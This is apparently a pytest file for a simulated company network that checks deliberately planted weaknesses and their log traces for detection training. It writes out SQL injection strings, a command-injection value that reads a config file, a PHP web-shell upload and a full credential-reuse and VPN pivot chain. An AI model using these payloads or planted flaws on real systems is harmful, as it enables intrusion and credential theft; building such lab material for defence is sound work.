"""Each planted gap behaves as documented in docs/WEAKNESSES.md, and leaves a trace
in a host log. These are the signals later layers learn to detect. The gaps are
confined to this lab: the virtual disks and the database still cannot touch the PC.
"""
import ftplib
import json
from urllib.parse import quote
import time

import pytest

from dobermann.company.core import clients
from dobermann.company.core.fabric import NetError
from dobermann.company.core.outside import Outside, vpn_dial, vpn_login


def test_w01_tracking_query_is_not_parameterised(co):
    """The public tracker concatenates its input, so a crafted reference returns
    rows it should not. The SIEM sees an unusual query in web01's app log."""
    normal = co.http(co.outside(), "GET", "http://web01/track?ref=BF-100037")
    assert "BF-100037" in normal.text
    probe = co.http(co.outside(), "GET", "http://web01/track?ref=" + quote("BF-100037' OR '1'='1"))
    assert probe.text.count("<tr>") > normal.text.count("<tr>")
    # The SIEM sees the attempt in the access log (as the server received it, url-encoded).
    assert "OR%20%271%27%3D%271" in co.log("web01", "nginx/access.log")


def test_w01_injection_still_cannot_write_to_the_pc(co, tmp_path):
    target = str(tmp_path / "x.db").replace("\\", "/")
    for ref in (f"x'; ATTACH DATABASE '{target}' AS y; --", "x' UNION SELECT load_extension('z'),2,3,4,5 --"):
        co.http(co.outside(), "GET", "http://web01/track?ref=" + quote(ref))
    assert not (tmp_path / "x.db").exists()


def test_w02_api_exposes_other_customers_shipments(co):
    """The by-id endpoint does not check ownership (an IDOR)."""
    net, src = Outside(co.state), co.outside()
    email, record = next((k, v) for k, v in co.company.credentials.items() if v["kind"] == "customer")
    token = json.loads(co.http(src, "POST", "https://api01/v1/token", {"Content-Type": "application/json"}, json.dumps({"email": email, "password": record["password"]}).encode()).text)["token"]
    mine = json.loads(co.http(src, "GET", "https://api01/v1/shipments", {"Authorization": f"Bearer {token}"}).text)
    mine_ids = {int(s["id"]) for s in mine}
    other = next(i for i in range(1, 400) if i not in mine_ids)
    reply = co.http(src, "GET", f"https://api01/v1/shipments/{other}", {"Authorization": f"Bearer {token}"})
    assert reply.status == 200 and json.loads(reply.text)["customer_id"] != record["customer_id"]


def test_w03_diagnostics_page_passes_input_to_a_command(co):
    """A field meant for a host name reaches the simulated shell, which runs on the
    web server's own virtual disk, never on the PC."""
    user = co.user(dept="operations")
    src = co.ip(user.workstation)
    cookie = co.web_login(src, "erp01", user.username)
    reply = co.form(src, "https://erp01/diagnostics", {"host": "db01; id; cat /srv/erp/config.ini"}, cookie)
    assert "uid=33(www-data)" in reply.text and "svc_erp" in reply.text
    assert "command='ping -c 3 db01; id; cat" in co.log("erp01", "erp.log")


def test_w04_uploaded_web_page_reaches_the_shell(co):
    """The intranet stores any uploaded file under the web root and 'runs' PHP."""
    user = co.user(dept="support")
    src = co.ip(user.workstation)
    cookie = co.web_login(src, "intra01", user.username)
    page = b'<?php system($_GET["c"]); ?>'
    boundary = "----probe"
    body = (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="note.php"\r\n'
            f"Content-Type: application/octet-stream\r\n\r\n").encode() + page + f"\r\n--{boundary}--\r\n".encode()
    up = co.http(src, "POST", "https://intra01/documents", {"Cookie": cookie, "Content-Type": f"multipart/form-data; boundary={boundary}"}, body)
    assert up.status in (200, 302)
    run = co.http(src, "GET", "https://intra01/uploads/note.php?c=id", {"Cookie": cookie})
    assert "uid=33(www-data)" in run.text
    assert "upload file='note.php'" in co.log("intra01", "intranet.log")


def test_anonymous_ftp_is_open(co):
    client = ftplib.FTP(timeout=8, source_address=(co.ip("ws-whs-03"), 0))
    client.connect(co.ip("files01"), 21)
    client.login()                                       # no account, reachable from inside
    assert "rates" in client.nlst() or "README.txt" in client.nlst()
    client.quit()
    assert "anonymous" in co.log("files01", "vsftpd.log").lower()


def test_redis_has_no_password(co):
    answer = co.run(clients.redis(co.company.fabric, co.ip("web01"), "cache01", "CONFIG", "GET", "requirepass"))
    assert answer in ([], ["requirepass", ""])
    assert co.run(clients.redis(co.company.fabric, co.ip("web01"), "cache01", "DBSIZE")) is not None


def test_a_password_sits_in_a_shared_document(co):
    link = co.run(clients.smb_connect(co.company.fabric, co.ip("ws-whs-03"), "files01", co.user(dept="warehouse").username, co.password(co.user(dept="warehouse").username)))
    found = co.run(link.ask(op="read", share="projects", path="TMS migration/deploy notes.txt"))
    import base64
    text = base64.b64decode(found["data"]).decode()
    assert "svc_report" in text and co.company.credentials["svc_report"]["password"] in text
    link.close()


def test_contractor_group_skips_mfa_and_lockout(co):
    """A documented exception that has outlived its end date."""
    contractor = co.company.directory.get("ext-dmercer")
    assert not co.company.policy.mfa_required(contractor, "vpn")
    directory = co.company.directory
    for _ in range(8):
        directory.authenticate("ext-dmercer", "wrong", "vpn", "vpn01", co.outside())
    assert not directory.get("ext-dmercer").locked()     # the lockout exception spares them
    assert any(e["policy"] == "lockout" and e["role"] == "contractor" for e in co.company.policy.data["exceptions"])


def test_the_whole_path_works_end_to_end(co):
    """Website reference -> contractor's reused password -> VPN -> a share ->
    the database login left in it. Each step is a real connection, and every host
    logs the source it actually saw. This is the trail the SIEM must reconstruct."""
    net = Outside(co.state)
    attacker = co.outside(201)
    contractor_password = co.company.credentials["ext-dmercer"]["password"]

    async def walk():
        # 1. The contractor reused the same password on the public portal and on their account.
        portal = await clients.http(net, attacker, "POST", "https://api01/v1/token", {"Content-Type": "application/json"},
                                    json.dumps({"email": "ext-dmercer@brackenfield.local", "password": contractor_password}).encode())
        assert portal.status == 200

        # 2. That password opens the VPN (the contractor group is exempt from the code).
        tunnel = await vpn_login(net, attacker, "ext-dmercer", contractor_password)
        pool_ip = tunnel["pool_ip"]

        # 3. Through the tunnel, read the project share and take the database login from it.
        reader, writer = await vpn_dial(net, attacker, tunnel, "files01", 4450)
        link = clients.JsonLink(reader, writer)
        await link.ask(op="negotiate", dialects=["DBM/1"])
        await link.ask(op="session_setup", user="ext-dmercer", password=contractor_password)
        note = await link.ask(op="read", share="projects", path="TMS migration/deploy notes.txt")
        import base64
        import configparser
        text = base64.b64decode(note["data"]).decode()
        password = next(l.split(": ", 1)[1].strip() for l in text.replace("password = ", "password: ").splitlines() if l.strip().startswith("password:"))
        link.close()

        # 4. Use it on the database, through the same tunnel. svc_report may read, not write.
        reader, writer = await vpn_dial(net, attacker, tunnel, "db01", 5432)
        results = await clients.pg_query(_TunnelNet(reader, writer), pool_ip, "db01", "svc_report", password, "erp", "SELECT value FROM integration_settings WHERE name = 'backup_target'")
        return pool_ip, results[0].rows

    pool_ip, rows = co.run(walk(), 40)
    assert rows and "svc_backup@backup01" in rows[0][0]
    # The database saw the VPN-pool address, not the attacker's: that is the pivot.
    assert pool_ip in co.log("db01", "postgresql/postgresql.log")
    assert "svc_report" in co.log("db01", "postgresql/postgresql.log")
    assert f"dst=db01:5432" in co.log("vpn01", "vpn.log")


class _TunnelNet:
    """Lets pg_query reuse a connection already opened through the VPN tunnel."""
    def __init__(self, reader, writer):
        self._pair = (reader, writer)

    async def connect(self, src, host, port, limit=2 ** 20, ssl=None):
        return self._pair
